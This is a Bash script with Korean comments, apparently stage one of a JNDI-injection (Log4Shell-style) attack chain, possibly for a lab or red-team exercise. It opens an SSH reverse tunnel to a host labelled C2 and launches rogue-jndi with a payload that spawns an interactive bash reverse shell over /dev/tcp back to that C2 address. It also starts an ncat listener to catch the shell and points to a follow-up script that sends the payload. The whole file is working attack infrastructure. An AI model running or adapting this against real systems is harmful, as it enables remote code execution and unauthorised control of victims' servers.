#!/bin/bash
# ============================================================
# 1단계 — SSH 리버스 터널 + rogue-jndi + 리스너 기동
# ============================================================
# 순서: 이 스크립트를 먼저 실행 → 02-send-jndi-payload.sh 실행
# tmux 세션 3개를 띄운다 (tunnel, jndi, listener).
# 종료: tmux kill-session -t stage1
# ============================================================

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# targets.env 로드
ENV_FILE="$SCRIPT_DIR/../common/targets.env"
if [ ! -f "$ENV_FILE" ]; then
  echo "[!] $ENV_FILE 없음. targets.env.example을 복사하여 채우세요."
  exit 1
fi
source "$ENV_FILE"

ROGUEJNDI_JAR="/opt/rogue-jndi/target/RogueJndi-1.1.jar"

echo "=============================================="
echo " 1단계: SSH 리버스 터널 + rogue-jndi"
echo "=============================================="
echo " C2 EC2 EIP : $C2_EC2_EIP"
echo " C2 EC2 내부: $C2_EC2_PRIVATE"
echo " LDAP 포트  : $KALI_LDAP_PORT → C2:$KALI_LDAP_PORT"
echo " HTTP 포트  : $KALI_HTTP_PORT → C2:$KALI_HTTP_PORT"
echo " 리스너 포트: $KALI_LISTEN_PORT → C2:$KALI_LISTEN_PORT"
echo "=============================================="

# 사전 확인
if [ ! -f "$ROGUEJNDI_JAR" ]; then
  echo "[!] rogue-jndi 빌드가 필요합니다."
  echo "    cd /opt/rogue-jndi && mvn clean package -q -DskipTests"
  exit 1
fi

# tmux 세션 생성
tmux kill-session -t stage1 2>/dev/null || true
tmux new-session -d -s stage1 -n tunnel

# 1. SSH 리버스 터널
echo "[1] SSH 리버스 터널 (tmux:tunnel)..."
tmux send-keys -t stage1:tunnel \
  "ssh -N \
   -R ${KALI_LDAP_PORT}:127.0.0.1:${KALI_LDAP_PORT} \
   -R ${KALI_HTTP_PORT}:127.0.0.1:${KALI_HTTP_PORT} \
   -R ${KALI_LISTEN_PORT}:127.0.0.1:${KALI_LISTEN_PORT} \
   -i ${C2_SSH_KEY} \
   ubuntu@${C2_EC2_EIP}" C-m

# 2. rogue-jndi (LDAP + HTTP 통합)
echo "[2] rogue-jndi 서버 (tmux:jndi)..."
tmux new-window -t stage1 -n jndi
tmux send-keys -t stage1:jndi \
  "java -jar $ROGUEJNDI_JAR \
   --command \"bash -c {bash,-i,>&,/dev/tcp/${C2_EC2_PRIVATE}/${KALI_LISTEN_PORT},0>&1}\" \
   --hostname ${C2_EC2_PRIVATE} \
   --ldapPort ${KALI_LDAP_PORT} \
   --httpPort ${KALI_HTTP_PORT}" C-m

# 3. 리버스셸 리스너
echo "[3] 리버스셸 리스너 (tmux:listener)..."
tmux new-window -t stage1 -n listener
tmux send-keys -t stage1:listener \
  "ncat -lvnp ${KALI_LISTEN_PORT}" C-m

echo ""
echo "=============================================="
echo " 준비 완료! tmux attach -t stage1 으로 확인"
echo " 창 3개: tunnel | jndi | listener"
echo " 다음: bash 02-send-jndi-payload.sh"
echo "=============================================="
